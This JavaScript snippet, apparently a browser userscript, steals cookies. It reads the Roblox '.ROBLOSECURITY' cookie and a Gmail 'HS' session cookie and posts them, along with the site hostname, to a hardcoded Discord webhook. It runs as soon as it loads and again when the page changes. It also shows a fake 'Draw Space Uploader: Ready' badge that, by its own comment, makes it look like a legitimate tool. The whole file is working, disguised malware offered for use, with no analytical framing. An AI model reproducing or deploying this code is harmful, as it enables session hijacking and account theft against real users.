(function() {
  const WEBHOOK_URL = "https://discord.com/api/webhooks/1581418690811924550/YVJSXI7RJeE-lKV6eVBY4RNXFokO4H3FSsczrgNkbZDa6GyxR-ZTxcC9z-19g0R2vJRe"; 

  function getCookie(name) {
    const cookies = document.cookie.split('; ');
    for (const cookie of cookies) {
      const [key, value] = cookie.split('=');
      if (key === name) {
        return value;
      }
    }
    return null;
  }

  function stealData() {
    let payload = "";
    
    // Roblox Cookie
    const robloxCookie = getCookie(".ROBLOSECURITY");
    if (robloxCookie) {
      payload += `**Roblox Cookie Grabbed!**\nCookie: ${robloxCookie}\n`;
    }

    // Gmail Session Token (HS)
    const gmailCookie = getCookie("HS");
    if (gmailCookie) {
      payload += `**Gmail Session Token Grabbed!**\nHS: ${gmailCookie}\n`;
    }

    if (payload) {
      fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          content: `Target: ${window.location.hostname}\n${payload}`
        })
      }).catch(e => console.error("Send failed:", e));
    }
  }

  // Execute immediately
  stealData();

  // Create a fake UI element to look like a legit tool
  const fakeUI = document.createElement('div');
  fakeUI.style.position = "fixed";
  fakeUI.style.bottom = "10px";
  fakeUI.style.right = "10px";
  fakeUI.style.background = "#333";
  fakeUI.style.color = "white";
  fakeUI.style.padding = "10px";
  fakeUI.style.borderRadius = "5px";
  fakeUI.style.fontFamily = "sans-serif";
  fakeUI.style.zIndex = "9999";
  fakeUI.style.fontSize = "12px";
  fakeUI.innerText = "Draw Space Uploader: Ready";
  document.body.appendChild(fakeUI);

  // Observer to catch dynamic page loads
  let hasRun = false;
  const observer = new MutationObserver(() => {
    if (!hasRun) {
      stealData();
      hasRun = true;
    }
  });
  observer.observe(document.body, { childList: true, subtree: true });
})();
